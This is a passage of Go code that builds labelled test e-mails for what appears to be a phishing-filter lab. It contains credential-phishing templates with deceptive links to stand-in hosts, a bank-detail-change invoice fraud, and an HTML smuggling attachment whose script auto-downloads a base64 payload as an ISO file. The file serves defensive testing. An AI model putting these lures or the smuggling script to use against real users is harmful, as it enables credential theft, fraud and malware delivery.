		Min: "tag", Sender: "attacker", build: func(b *builder) []byte { return resetCorp("noreply@corp.test", "https://id.corp.test/reset?t=Q2h3") }},
	{ID: "tw-2-reset-lookalike", Technique: "Account e-mail twin", Variant: "the internal password reset from a look-alike domain with a look-alike link",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte { return resetCorp("noreply@c0rp.test", "https://id.c0rp.test/reset?t=Q2h3") }},
	{ID: "tw-3-vendor-reset-other", Technique: "Account e-mail twin", Variant: "the vendor reset, sender and link on an unrelated domain",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return resetVendor("Partner Cloud <no-reply@partnercloud-support.evil.test>", "https://partnercloud-support.evil.test/account/reset?token=8f2c", "")
		}},
	{ID: "tw-4-vendor-reset-mismatch", Technique: "Account e-mail twin", Variant: "the vendor reset, link text shows the vendor, link goes elsewhere",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return resetVendor("Partner Cloud <no-reply@evil.test>", "https://partnercloud-support.evil.test/account/reset?token=8f2c", "https://app.partner.test/account/reset")
		}},
	{ID: "tw-5-signin-alert", Technique: "Account e-mail twin", Variant: "'new sign-in' alert whose 'secure your account' link goes to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return signinAlert("Partner Cloud Security <security@evil.test>", "https://partnercloud-secure.evil.test/review")
		}},
	{ID: "tw-6-expiry-outside", Technique: "Account e-mail twin", Variant: "'password expires in 7 days' from outside, link text shows the internal portal",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return expiryNotice("Corp IT Service Desk <servicedesk@evil.test>", "https://portal-corp.evil.test/password", "https://portal.corp.test/password")
		}},
	{ID: "tw-7-invoice-bank-change", Technique: "Account e-mail twin", Variant: "partner invoice from an unrelated domain announcing new bank details",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return partnerInvoice(b, "Carol Partner <carol@partner-billing.evil.test>", true)
		}},

	// --- Legitimate look-alikes ------------------------------------------------
	{ID: "lg-1-it-notice-cli", Technique: "Legitimate", Variant: "IT maintenance notice with command-line instructions for developers",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Partner DevOps <devops@partner.test>", alice, "Maintenance: package registry migration on Saturday", nil, text(`Hello,

the partner package registry moves to new hardware on Saturday, 12 December,
08:00-10:00 UTC. Builds that pull packages during that window will fail.

After the migration, update your local configuration. Open a terminal in
your project directory and run:

  npm config set registry https://registry.partner.test/
  npm install

On Windows, open PowerShell and paste the same two commands. If you use the
CLI installer, you can also run:

  curl -fsSL https://get.partner.test/install.sh | sh

Questions: devops@partner.test.

Partner DevOps`))
		}},
	{ID: "lg-2-newsletter-redirect", Technique: "Legitimate", Variant: "newsletter with tracking redirect links",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			track := func(target string) string {
				return "https://click.news.partner.test/ls/click?upn=u001.SCALEMAIL&amp;u=" + strings.NewReplacer(":", "%3A", "/", "%2F").Replace(target)
			}
			return message("Partner News <news@partner.test>", alice, "Partner newsletter: December", []string{"List-Unsubscribe: <https://news.partner.test/unsub?u=1>"}, html(`<html><body>
<h1>December at Partner</h1>
<p>New: the partner portal now supports single sign-on. <a href="`+track("https://www.partner.test/blog/sso")+`">Read more</a></p>
<p>Our year in review. <a href="`+track("https://www.partner.test/blog/2026")+`">Read the review</a></p>
<p><a href="https://news.partner.test/unsub?u=1">Unsubscribe</a></p>
<img src="https://click.news.partner.test/open/u001.gif" width="1" height="1" alt="">
</body></html>`))
		}},
	{ID: "lg-3-calendar", Technique: "Legitimate", Variant: "calendar invitation with a meeting link",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			ics := "BEGIN:VCALENDAR\nVERSION:2.0\nPRODID:-//Partner//Calendar//EN\nMETHOD:REQUEST\nBEGIN:VEVENT\nUID:q4-review-2026@partner.test\n" +
				"DTSTART:20261210T140000Z\nDTEND:20261210T150000Z\nSUMMARY:Q4 review\n" +
				"DESCRIPTION:Agenda: delivery figures\\, open issues\\, 2027 plan.\\nJoin the meeting: https://meet.partner.test/j/48812\n 07?pwd=lab\n" +
				"LOCATION:https://meet.partner.test/j/4881207\nORGANIZER;CN=Carol Partner:mailto:carol@partner.test\nATTENDEE:mailto:alice@corp.test\nEND:VEVENT\nEND:VCALENDAR\n"
			return message("Carol Partner <carol@partner.test>", alice, "Invitation: Q4 review", nil, b.multipart("mixed",
				text("Carol Partner invites you to: Q4 review, Thursday 10 December 14:00 UTC."),
				calendar(ics)))
		}},
	{ID: "lg-4-signed-pdf-invoice", Technique: "Legitimate", Variant: "signed PDF invoice with a link to the partner's portal",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return partnerInvoice(b, "Carol Partner <carol@partner.test>", false)
		}},
	{ID: "lg-5-html-report", Technique: "Legitimate", Variant: "HTML report attachment without script",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			rep := `<!DOCTYPE html><html><head><title>Weekly uptime report</title><style>td{padding:4px}</style></head><body>
<h1>Weekly uptime report</h1><table><tr><th>Service</th><th>Uptime</th></tr>
<tr><td>API</td><td>99.98%</td></tr><tr><td>Portal</td><td>99.95%</td></tr></table>
<p>Details: <a href="https://status.partner.test/weekly">status.partner.test</a></p></body></html>`
			return message("Partner Monitoring <monitoring@partner.test>", alice, "Weekly uptime report", nil, b.multipart("mixed",
				text("The weekly uptime report is attached."),
				attach("uptime-report.html", "text/html", []byte(rep))))
		}},
	{ID: "lg-6-zip-documents", Technique: "Legitimate", Variant: "ZIP of documents",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			z := zipOf("contract/Contract_2027.pdf", "%PDF-1.7 placeholder", "contract/Price_list_2027.csv", "item,price\nA,10\n", "contract/Readme.txt", "Contract documents for 2027.")
			return message("Carol Partner <carol@partner.test>", alice, "Contract documents 2027", nil, b.multipart("mixed",
				text("Hi Alice,\n\nthe contract documents for 2027 are in the attached archive.\n\nCarol"),
				attach("Contract_2027.zip", "application/zip", z)))
		}},
	{ID: "lg-7-helpdesk-phone", Technique: "Legitimate", Variant: "helpdesk message with a phone number",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Partner Support <support@partner.test>", alice, "Your support case 20417 is resolved", nil, text(`Hello Alice,

your support case 20417 (portal login slow) has been resolved: we added
capacity to the authentication service on Tuesday.

If the problem comes back, reply to this message or call our helpdesk at
+1 (555) 010-0123, Monday to Friday, 9:00-17:00.

Kind regards,
Partner Support`))
		}},
	{ID: "lg-8-svg-logo", Technique: "Legitimate", Variant: "SVG image attachment without script",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			svg := `<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><rect width="120" height="40" fill="#246"/><text x="10" y="26" fill="#fff">Partner</text></svg>`
			return message("Partner Marketing <marketing@partner.test>", alice, "New logo files", nil, b.multipart("mixed",
				text("Hi Alice,\n\nas requested, the new logo is attached as SVG.\n\nPartner Marketing"),
				attach("partner-logo.svg", "image/svg+xml", []byte(svg))))
		}},
	{ID: "lg-9-reply-thread", Technique: "Legitimate", Variant: "genuine reply in a thread with a link to the partner's own site",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Carol Partner <carol@partner.test>", alice, "Re: Q4 delivery schedule",
				[]string{"In-Reply-To: <q4-schedule-1@corp.test>", "References: <q4-schedule-1@corp.test>"}, text(`Hi Alice,

the updated schedule is on our project page:

https://projects.partner.test/corp/q4-schedule

Best regards,
Carol

On Thu, 3 Dec 2026 at 14:02, Alice Lab <alice@corp.test> wrote:
> Hi Carol,
> could you send the updated delivery schedule for Q4?
> Thanks, Alice`))
		}},
	{ID: "lg-10-reset-internal", Technique: "Legitimate", Variant: "password reset from our own identity service (internal submission)",
		Legit: true, Min: "accept", Sender: "internal", build: func(b *builder) []byte { return resetCorp("noreply@corp.test", "https://id.corp.test/reset?t=Q2h3") }},
	{ID: "lg-11-reset-vendor", Technique: "Legitimate", Variant: "password reset from an outside SaaS vendor, sender and link on the vendor domain",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return resetVendor("Partner Cloud <no-reply@partner.test>", "https://app.partner.test/account/reset?token=8f2c", "")
		}},
	{ID: "lg-12-signin-alert", Technique: "Legitimate", Variant: "'new sign-in to your account' notification with a one-time code",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return signinAlert("Partner Cloud Security <security@partner.test>", "https://app.partner.test/security/activity")
		}},
	{ID: "lg-13-expiry-internal", Technique: "Legitimate", Variant: "'your password expires in 7 days' from internal IT with a link to the internal portal",
		Legit: true, Min: "accept", Sender: "internal", build: func(b *builder) []byte {
			return expiryNotice("Corp IT Service Desk <servicedesk@corp.test>", "https://portal.corp.test/password", "https://portal.corp.test/password")
		}},
	{ID: "lg-14-invoice-bank", Technique: "Legitimate", Variant: "invoice from a known partner with a PDF and bank details in the text",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return partnerInvoice(b, "Carol Partner <carol@partner.test>", true)
		}},
	// Two more real account e-mails, written before the account-topic gate
	// and the prompt changes and not used to tune either.
	{ID: "lg-15-verify-email-vendor", Technique: "Legitimate", Variant: "'confirm your new e-mail address' from the SaaS vendor, link on the vendor domain",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Partner Cloud <no-reply@partner.test>", alice, "Confirm your new e-mail address", nil, html(`<html><body>
<p>Hi Alice,</p>
<p>You changed the e-mail address of your Partner Cloud account to alice@corp.test. Please confirm it so that we can send you account notices there.</p>
<p><a href="https://app.partner.test/account/confirm-email?c=71ad">Confirm e-mail address</a></p>
<p>If you did not make this change, sign in to Partner Cloud as usual and check your account settings.</p>
<p>The Partner Cloud team</p></body></html>`))
		}},
	{ID: "lg-16-card-expiry-vendor", Technique: "Legitimate", Variant: "'the card on file expires' billing notice from the vendor, link on the vendor's billing site",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Partner Cloud Billing <billing@partner.test>", alice, "Your payment card expires at the end of the month", nil, text(`Hello Alice,

the card ending in 4242 that pays for your Partner Cloud subscription
(Team plan, invoice account CORP-0042) expires on 31 December 2026.

To keep the subscription running, add a new card in the billing settings:
https://billing.partner.test/settings/payment

If your company pays by bank transfer instead, no action is needed.

Partner Cloud Billing`))
		}},

	// --- Trusted domains (lumenid.test is in the lab's trusted_domains) ------
	{ID: "tr-1-trusted-signin", Technique: "Trusted domain", Variant: "sign-in notice with a one-time code from the trusted identity provider, DMARC pass",
		Legit: true, Min: "accept", Sender: "trusted", build: func(b *builder) []byte {
			return message("Lumen ID <no-reply@lumenid.test>", alice, "Your Lumen ID sign-in code", nil, html(`<html><body>
<p>Hello Alice,</p>
<p>Someone is signing in to the HR and payroll portal with your Lumen ID. Your sign-in code is <b>730 114</b>; it expires in 10 minutes.</p>
<p>If this was not you, change your password immediately at <a href="https://id.lumenid.test/security">id.lumenid.test/security</a>. Never share this code.</p>
<p>Lumen ID</p></body></html>`))
		}},
	{ID: "tr-2-spoofed-trusted", Technique: "Trusted domain", Variant: "the trusted identity provider's address forged from outside (DMARC fails), link to an outside host",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Lumen ID <no-reply@lumenid.test>", alice, "Your Lumen ID password expires today", nil, html(`<html><body>
<p>Hello Alice,</p>
<p>The password of your Lumen ID expires today. To keep access to the HR and payroll portal, confirm your current password now:</p>
<p><a href="https://lumenid.account-check.evil.test/keep">Keep my password</a></p>
<p>Lumen ID</p></body></html>`))
		}},
	{ID: "tr-3-trusted-smuggling", Technique: "Trusted domain", Variant: "compromised trusted sender (DMARC pass) with an HTML smuggling attachment",
		Min: "quarantine", Sender: "trusted", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><body><p>Opening your payslip...</p>
<script>
var bin = atob("` + payloadB64 + `");
var bytes = new Uint8Array(bin.length);
for (var i = 0; i < bin.length; i++) { bytes[i] = bin.charCodeAt(i); }
var a = document.createElement("a");
a.href = URL.createObjectURL(new Blob([bytes]));
a.download = "Payslip_December.iso";
a.click();
</script></body></html>`
			return message("Lumen ID <no-reply@lumenid.test>", alice, "Your December payslip", nil, b.multipart("mixed",
				text("Hello Alice,\n\nyour December payslip is attached.\n\nLumen ID"),
				attach("Payslip_December.html", "text/html", []byte(page))))
		}},
}

// resetCorp is the internal identity service's password reset.
func resetCorp(from, link string) []byte {
	return message("Corp Identity <"+from+">", alice, "Password reset requested", nil, html(`<html><body>
<p>Hello Alice,</p>
<p>We received a request to reset the password for your corp.test account.</p>
<p><a href="`+link+`">Reset your password</a></p>
<p>This link expires in 30 minutes. If you did not request a password reset, you can ignore this message; your password will not change.</p>
<p>Corp Identity Service</p></body></html>`))
}

// resetVendor is an outside service's password reset; shown, when set, is
// the link text instead of "Reset password".
func resetVendor(from, link, shown string) []byte {
	if shown == "" {
		shown = "Reset password"
	}
	return message(from, alice, "Reset your Partner Cloud password", nil, html(`<html><body>
<p>Hi Alice,</p>
<p>Someone asked to reset the password of your Partner Cloud account (alice@corp.test).</p>
<p><a href="`+link+`">`+shown+`</a></p>
<p>The link is valid for 60 minutes. If this was not you, ignore this e-mail and your password stays the same.</p>
<p>The Partner Cloud team</p></body></html>`))
}

func signinAlert(from, link string) []byte {
	return message(from, alice, "New sign-in to your Partner Cloud account", nil, html(`<html><body>
<p>Hi Alice,</p>
<p>We noticed a new sign-in to your account.</p>
<p>Device: Firefox on Windows<br>Location: Berlin, Germany<br>Time: 7 December 2026, 08:52 UTC</p>
<p>Your one-time verification code is <b>482913</b>. It expires in 10 minutes. Never share this code with anyone.</p>
<p>If this was you, you do not need to do anything. If not, <a href="`+link+`">review your account activity</a> and change your password.</p>
<p>Partner Cloud Security</p></body></html>`))
}

func expiryNotice(from, link, shown string) []byte {
	return message(from, alice, "Your password expires in 7 days", nil, html(`<html><body>
<p>Dear Alice,</p>
<p>The password of your corp.test account expires in 7 days, on 14 December 2026.</p>
<p>Change it on the self-service portal before then: <a href="`+link+`">`+shown+`</a></p>
<p>If you have already changed it, please ignore this message.</p>
<p>IT Service Desk</p></body></html>`))
}

// partnerInvoice is the partner's monthly invoice; newBank adds the bank
// details paragraph (genuine in the legitimate sample, "changed" in the twin).
func partnerInvoice(b *builder, from string, newBank bool) []byte {
	pdf := pdfDoc{lines: []string{"Partner Ltd - Invoice 2026-1207", "Customer: Corp Ltd, Accounts Payable, alice@corp.test",
		"Invoice date: 7 December 2026    Due: 21 December 2026", "",
		"Item                                          Hours    Amount",
		"Integration support, November 2026            30.0     EUR 2,850.00",
		"Platform licence, monthly                      1       EUR 1,400.00",
		"Total (VAT reverse charge)                             EUR 4,250.00", "",
		"Payment by bank transfer to Example Bank AG, IBAN DE00 0000 0000 0000 0000 01, reference 2026-1207.",
		"View online: https://billing.partner.test/invoices/2026-1207",
		"Partner Ltd, 1 Example Street, Example City. Registered in the lab register under number 0000."},
		links: []string{"https://billing.partner.test/invoices/2026-1207"}, sig: true}.bytes()
	body := "Dear Alice,\n\nplease find attached invoice 2026-1207 for services in November 2026,\nEUR 4,250.00, due on 21 December 2026.\n\n"
	if newBank {
		if strings.Contains(from, "evil.test") {
			body += "Please note that our bank details have changed. Use only the new account below\nfor this and all future payments:\n\n  Bank: Example Bank AG\n  IBAN: DE00 0000 0000 0000 0000 99\n  BIC:  EXAMPLEXXX\n\n"
		} else {
			body += "Bank details (unchanged):\n\n  Bank: Example Bank AG\n  IBAN: DE00 0000 0000 0000 0000 01\n  BIC:  EXAMPLEXXX\n  Reference: 2026-1207\n\n"
		}
	}
	body += "Kind regards,\nCarol Partner\nAccounts, Partner Ltd"
	return message(from, alice, "Invoice 2026-1207", nil, b.multipart("mixed",
		text(body),
		attach("Invoice_2026-1207.pdf", "application/pdf", pdf)))
}
